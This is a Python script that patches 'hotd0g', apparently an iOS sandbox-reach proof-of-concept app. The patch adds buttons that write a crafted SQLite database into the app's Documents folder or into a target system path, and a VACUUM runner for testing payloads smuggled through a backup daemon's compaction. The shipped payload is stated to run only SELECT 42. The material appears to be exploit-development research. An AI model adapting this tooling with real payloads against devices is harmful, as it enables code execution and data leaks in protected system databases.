#!/usr/bin/env python3
"""
patch_hotd0g.py - add a test-only "Write benign_smuggle.db" button to hotd0g.

Usage:
    python3 patch_hotd0g.py [path-to-hotd0g-source]

[path-to-hotd0g-source] can be:
  * the folder that contains ContentView.swift / Hotd0gShim.m / Hotd0gShim.h
    (normally <hotd0g>/poc/hotd0g),
  * <hotd0g>/poc,
  * or the hotd0g repo root.
If omitted, the script tries research/upstream/hotd0g/poc/hotd0g next to this
file (workspace layout).

What it changes (3 files, originals saved as *.pre-smuggle-test.bak):
  * Hotd0gShim.h : declares hd_write(NSString *path, NSData *data)
  * Hotd0gShim.m : implements hd_write() with open(O_WRONLY|O_CREAT|O_TRUNC)+write
  * ContentView.swift : adds a "Test SQLite (VACUUM smuggling)" section with
      - "Write benign_smuggle.db to Documents"  (writes the embedded base64 DB
        into the app's own Documents folder: .../Containers/Data/Application/
        <UUID>/Documents/benign_smuggle.db, always writable by the app itself)
      - "Delete benign_smuggle.db"
    and embeds lab/tests/benign_smuggle.db as base64 (BENIGN_SMUGGLE_B64).
The DB is benign: during a backup, VACUUM only executes SELECT 42 to create a
table pwn(v) in the compacted copy.  No memory-corruption content (no FTS5).
The source tree is NOT modified in place unless you pass its path; a copy of
the upstream repo can be patched freely.  hotd0g is GPL-3.0: this patch is
offered under the same license.
"""
import os
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
B64_PATH = os.path.join(HERE, "benign_smuggle.b64")
ORIG_SHA256 = "d6b00a42790af5ebd65910669d36f43e343b44e22793db575043a99a3f7e16ce"
MARKER = "benign-smuggle test"

SECTION = '''
                // BEGIN benign-smuggle test
                Section("Test SQLite (VACUUM smuggling)") {
                    Button("Write benign_smuggle.db to Documents") { writeBenignSmuggleDB() }
                    Button("Delete benign_smuggle.db") { deleteBenignSmuggleDB() }
                    Button("Write test DB to Target Path") { writeSmuggleDBToTargetPath() }
                    Button("Delete test DB at Target Path") { deleteSmuggleDBAtTargetPath() }
                    Button("Run VACUUM test (Documents)") { runVacuumTest() }
                }
                // END benign-smuggle test
'''

FUNCS = '''    // BEGIN benign-smuggle test
    // Test-only: write a crafted SQLite DB into THIS app's own Documents folder.
    // The DB is benign: during backup VACUUM it only runs SELECT 42.
    func writeBenignSmuggleDB() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let p = docs.appendingPathComponent("benign_smuggle.db").path
        guard let data = Data(base64Encoded: BENIGN_SMUGGLE_B64, options: .ignoreUnknownCharacters) else {
            console.append("test db: bad embedded base64")
            return
        }
        let r = asDict(hd_write(p, data))
        console.append("test db: write ok=\\(r.bool("ok")) errno=\\(r["errnoValue"] ?? "?") bytes=\\(r["size"] ?? "?")")
        console.append("test db: path=\\(p)")
        let st = asDict(hd_status(p))
        console.append("test db: exists=\\(st.bool("exists")) size=\\(st["size"] ?? "?") writable=\\(st.bool("writable"))")
    }

    func deleteBenignSmuggleDB() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let p = docs.appendingPathComponent("benign_smuggle.db").path
        do {
            try FileManager.default.removeItem(atPath: p)
            console.append("test db: removed \\(p)")
        } catch {
            console.append("test db: remove failed: \\(error.localizedDescription)")
        }
    }

    // Write/delete the same benign DB at the Target Path field (Media, Library, ...).
    // Run the matching Reach first (photos for Media, fid= for Library) so the
    // consumed sandbox extension covers the path. Benign DB only, nothing else.
    func targetSmugglePath() -> String? {
        var base = path.trimmingCharacters(in: .whitespacesAndNewlines)
        while base.hasSuffix("/") { base.removeLast() }
        guard !base.isEmpty else {
            console.append("test db@target: Target Path is empty")
            return nil
        }
        return base + "/benign_smuggle.db"
    }

    func writeSmuggleDBToTargetPath() {
        guard let p = targetSmugglePath() else { return }
        guard let data = Data(base64Encoded: BENIGN_SMUGGLE_B64, options: .ignoreUnknownCharacters) else {
            console.append("test db@target: bad embedded base64")
            return
        }
        let r = asDict(hd_write(p, data))
        console.append("test db@target: write ok=\\(r.bool(\"ok\")) errno=\\(r[\"errnoValue\"] ?? \"?\") bytes=\\(r[\"size\"] ?? \"?\")")
        console.append("test db@target: path=\\(p)")
        let st = asDict(hd_status(p))
        console.append("test db@target: exists=\\(st.bool(\"exists\")) size=\\(st[\"size\"] ?? \"?\") writable=\\(st.bool(\"writable\"))")
    }

    func deleteSmuggleDBAtTargetPath() {
        guard let p = targetSmugglePath() else { return }
        do {
            try FileManager.default.removeItem(atPath: p)
            console.append("test db@target: removed \\(p)")
        } catch {
            console.append("test db@target: remove failed: \\(error.localizedDescription)")
        }
    }

    // Run VACUUM locally on a written test DB (same sqlite code path backupd
    // uses) and print the smuggled results — payload iteration without a
    // Windows backup cycle. The crash oracle is never vacuumed here.
    func runVacuumTest() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        var found = false
        for n in ["benign_smuggle.db", "testc_leak.db"] {
            let p = docs.appendingPathComponent(n).path
            guard asDict(hd_status(p)).bool("exists") else { continue }
            found = true
            // Snapshot the pristine file once, before the first VACUUM (name
            // without ".db" suffix so backup inspect name-matching ignores it).
            let snap = docs.appendingPathComponent("preVac_" + n.replacingOccurrences(of: ".db", with: "") + ".bak").path
            if !FileManager.default.fileExists(atPath: snap) {
                do {
                    try FileManager.default.copyItem(atPath: p, toPath: snap)
                    console.append("test vac: snapshot saved \\(snap)")
                } catch {
                    console.append("test vac: snapshot failed: \\(error.localizedDescription)")
                }
            }
            let r = asDict(hd_vacuum_test(p))
            console.append("test vac: file=\\(p)")
            console.append("test vac: open ok=\\(r.bool("ok")) rc=\\(r["openRc"] ?? "?")")
            console.append("test vac: VACUUM rc=\\(r["vacuumRc"] ?? "?") err=\\(r["vacuumErr"] ?? "-")")
            console.append("test vac: pwn=\\(r["pwn"] ?? "?")")
            console.append("test vac: leak=\\(r["leak"] ?? "?")")
        }
        if asDict(hd_status(docs.appendingPathComponent("testc_crash_rtree.db").path)).bool("exists") {
            console.append("test vac: note: testc_crash_rtree.db present — never vacuumed here (C2/backup protocol only)")
        }
        if !found {
            console.append("test vac: no test db in Documents — press a Write button first")
        }
    }
    // END benign-smuggle test

'''

SECTION_ANCHOR = '                Section("Log") {'
CLEAR_ANCHOR = '                    Button("Clear") { console.output = "" }'
IMPORT_ANCHOR = 'import SwiftUI'
FUNC_ANCHOR = '    /// Prove the reach: resolve the path, then list it, read one file, and show the'
H_ANCHOR = 'NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes);'

WRITE_M = '''
#pragma mark - benign-smuggle test helper (writes a file)

NSDictionary *hd_write(NSString *path, NSData *data) {
    const char *p = path ? path.fileSystemRepresentation : NULL;
    if (!p || !data) return @{ @"ok": @NO, @"errnoValue": @(EINVAL) };
    int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(errno) };
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    size_t left = (size_t)data.length, done = 0;
    while (left > 0) {
        ssize_t n = write(fd, bytes + done, left);
        if (n <= 0) {
            int e = errno;
            close(fd);
            unlink(p);
            return @{ @"ok": @NO, @"errnoValue": @(e) };
        }
        done += (size_t)n;
        left -= (size_t)n;
    }
    fsync(fd);
    close(fd);
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(data.length) };
}
'''

VACUUM_M = '''
#pragma mark - benign-smuggle test helper (VACUUM runner, dlopen'd sqlite3)

// Run VACUUM on a test DB and read back the smuggled results — the same sqlite
// code path backupd uses, executed in-app so payloads can be iterated without
// a Windows backup cycle. System libsqlite3 is dlopen'd (no link-time change,
// same pattern as the dlopen probes above). The crash oracle is never opened.
static void *g_vac_hs = NULL;
static int (*g_vac_open)(const char *, void **, int, const char *);
static int (*g_vac_exec)(void *, const char *, int (*)(void *, int, char **, char **), void *, char **);
static int (*g_vac_close)(void *);
static int (*g_vac_gettable)(void *, const char *, char ***, int *, int *, char **);
static void (*g_vac_freetable)(char **);
static void (*g_vac_free)(void *);
static const char *(*g_vac_errmsg)(void *);

static int hd_vac_dummy_cb(void *a, int b, char **c, char **d) {
    (void)a; (void)b; (void)c; (void)d; return 0;
}

static NSString *hd_vac_read(void *db, const char *sql) {
    char **res = NULL;
    int nr = 0, nc = 0;
    char *err = NULL;
    int rc = g_vac_gettable(db, sql, &res, &nr, &nc, &err);
    if (err) {
        NSString *s = [NSString stringWithUTF8String:err];
        g_vac_free(err);
        if (rc != 0) return [NSString stringWithFormat:@"error: %@", s ?: @"?"];
    }
    if (rc != 0 || !res) return @"query failed";
    NSMutableArray *rows = [NSMutableArray array];
    for (int i = 1; i <= nr; i++) {  // row 0 = column headers
        const char *cell = res[i * nc];
        [rows addObject: cell ? [NSString stringWithUTF8String:cell] : @"NULL"];
    }
    g_vac_freetable(res);
    return rows.count ? [rows componentsJoinedByString:@" | "] : @"(0 rows)";
}

NSDictionary *hd_vacuum_test(NSString *path) {
    const char *p = path ? path.fileSystemRepresentation : NULL;
    if (!p) return @{ @"ok": @NO, @"error": @"null path" };
    if (!g_vac_hs) {
        g_vac_hs = dlopen("/usr/lib/libsqlite3.dylib", RTLD_LAZY);
        if (g_vac_hs) {
            g_vac_open = (int (*)(const char *, void **, int, const char *))dlsym(g_vac_hs, "sqlite3_open_v2");
            g_vac_exec = (int (*)(void *, const char *, int (*)(void *, int, char **, char **), void *, char **))dlsym(g_vac_hs, "sqlite3_exec");
            g_vac_close = (int (*)(void *))dlsym(g_vac_hs, "sqlite3_close");
            g_vac_gettable = (int (*)(void *, const char *, char ***, int *, int *, char **))dlsym(g_vac_hs, "sqlite3_get_table");
            g_vac_freetable = (void (*)(char **))dlsym(g_vac_hs, "sqlite3_free_table");
            g_vac_free = (void (*)(void *))dlsym(g_vac_hs, "sqlite3_free");
            g_vac_errmsg = (const char *(*)(void *))dlsym(g_vac_hs, "sqlite3_errmsg");
        }
    }
    if (!g_vac_hs || !g_vac_open || !g_vac_exec || !g_vac_close || !g_vac_gettable || !g_vac_freetable || !g_vac_errmsg)
        return @{ @"ok": @NO, @"error": @"sqlite3 dlopen/dlsym failed" };
    void *db = NULL;
    int rc = g_vac_open(p, &db, 2 /* SQLITE_OPEN_READWRITE */, NULL);
    if (rc != 0) {
        NSString *msg = (db && g_vac_errmsg) ? [NSString stringWithUTF8String:g_vac_errmsg(db)] : nil;
        if (db) g_vac_close(db);
        return @{ @"ok": @NO, @"openRc": @(rc), @"error": msg ?: @"open failed" };
    }
    char *err = NULL;
    rc = g_vac_exec(db, "VACUUM;", hd_vac_dummy_cb, NULL, &err);
    NSString *vErr = @"-";
    if (err) {
        vErr = [NSString stringWithUTF8String:err] ?: @"?";
        g_vac_free(err);
    }
    NSString *pwn = hd_vac_read(db, "SELECT v FROM pwn");
    NSString *leak = hd_vac_read(db, "SELECT v FROM leak");
    g_vac_close(db);
    return @{
        @"ok": @YES,
        @"openRc": @0,
        @"vacuumRc": @(rc),
        @"vacuumErr": vErr,
        @"pwn": pwn ?: @"?",
        @"leak": leak ?: @"?",
    };
}
'''


def find_src(arg):
    candidates = []
    if arg:
        a = os.path.abspath(arg)
        candidates = [a, os.path.join(a, "poc", "hotd0g"), os.path.join(a, "hotd0g")]
    else:
        here = HERE
        candidates = [
            os.path.normpath(os.path.join(here, "..", "..", "research", "upstream", "hotd0g", "poc", "hotd0g")),
        ]
    for c in candidates:
        if os.path.isfile(os.path.join(c, "ContentView.swift")) and os.path.isfile(os.path.join(c, "Hotd0gShim.m")):
            return c
    sys.exit("ERROR: hotd0g source folder not found. Pass the folder containing ContentView.swift and Hotd0gShim.m")


def backup_once(path):
    bak = path + ".pre-smuggle-test.bak"
    if not os.path.exists(bak):
        shutil.copy2(path, bak)


def wrap96(s, width=96):
    return "\n".join(s[i:i + width] for i in range(0, len(s), width))


def main():
    src = find_src(sys.argv[1] if len(sys.argv) > 1 else None)
    with open(B64_PATH, "r", encoding="ascii") as f:
        b64 = "".join(f.read().split())
    print("hotd0g source:", src)
    print("embedded DB   : %d base64 chars (benign_smuggle.db sha256 %s)" % (len(b64), ORIG_SHA256))

    # --- Hotd0gShim.h
    p = os.path.join(src, "Hotd0gShim.h")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("Hotd0gShim.h already patched")
    else:
        if H_ANCHOR not in s:
            sys.exit("ERROR: anchor not found in Hotd0gShim.h")
        backup_once(p)
        s = s.replace(H_ANCHOR, H_ANCHOR + "\nNSDictionary *hd_write(NSString *path, NSData *data);  // benign-smuggle test helper"
                      + "\nNSDictionary *hd_vacuum_test(NSString *path);  // benign-smuggle VACUUM runner (dlopen sqlite3)", 1)
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    # --- Hotd0gShim.m
    p = os.path.join(src, "Hotd0gShim.m")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("Hotd0gShim.m already patched")
    else:
        backup_once(p)
        if not s.endswith("\n"):
            s += "\n"
        s += WRITE_M + VACUUM_M
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    # --- ContentView.swift
    p = os.path.join(src, "ContentView.swift")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("ContentView.swift already patched")
    else:
        if SECTION_ANCHOR not in s or FUNC_ANCHOR not in s:
            sys.exit("ERROR: anchors not found in ContentView.swift")
        if CLEAR_ANCHOR not in s:
            sys.exit("ERROR: Clear-button anchor not found in ContentView.swift")
        backup_once(p)
        s = s.replace(SECTION_ANCHOR, SECTION.lstrip("\n") + "\n" + SECTION_ANCHOR, 1)
        s = s.replace(FUNC_ANCHOR, FUNCS + FUNC_ANCHOR, 1)
        # "Copy log" next to "Clear" (user request: no more select-all).
        if "import UIKit" not in s:
            s = s.replace(IMPORT_ANCHOR, IMPORT_ANCHOR + "\nimport UIKit", 1)
        s = s.replace(CLEAR_ANCHOR,
                      '                    Button("Copy log") {\n'
                      '                        UIPasteboard.general.string = console.output\n'
                      '                        console.append("log: copied to clipboard (\\(console.output.count) chars)")\n'
                      '                    }\n' + CLEAR_ANCHOR, 1)
        if not s.endswith("\n"):
            s += "\n"
        s += ('\n// BEGIN benign-smuggle test\n'
              '// Base64 of lab/tests/benign_smuggle.db (sha256 %s).\n'
              '// Test-only, benign: VACUUM of this DB only executes SELECT 42.\n'
              'private let BENIGN_SMUGGLE_B64 = """\n%s\n"""\n'
              '// END benign-smuggle test\n') % (ORIG_SHA256, wrap96(b64))
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    print("done. Rebuild/reinstall hotd0g (e.g. `xtool-beta dev run --scheme hotd0g`),")
    print("open the app, press 'Write benign_smuggle.db to Documents', check the log.")


if __name__ == "__main__":
    main()
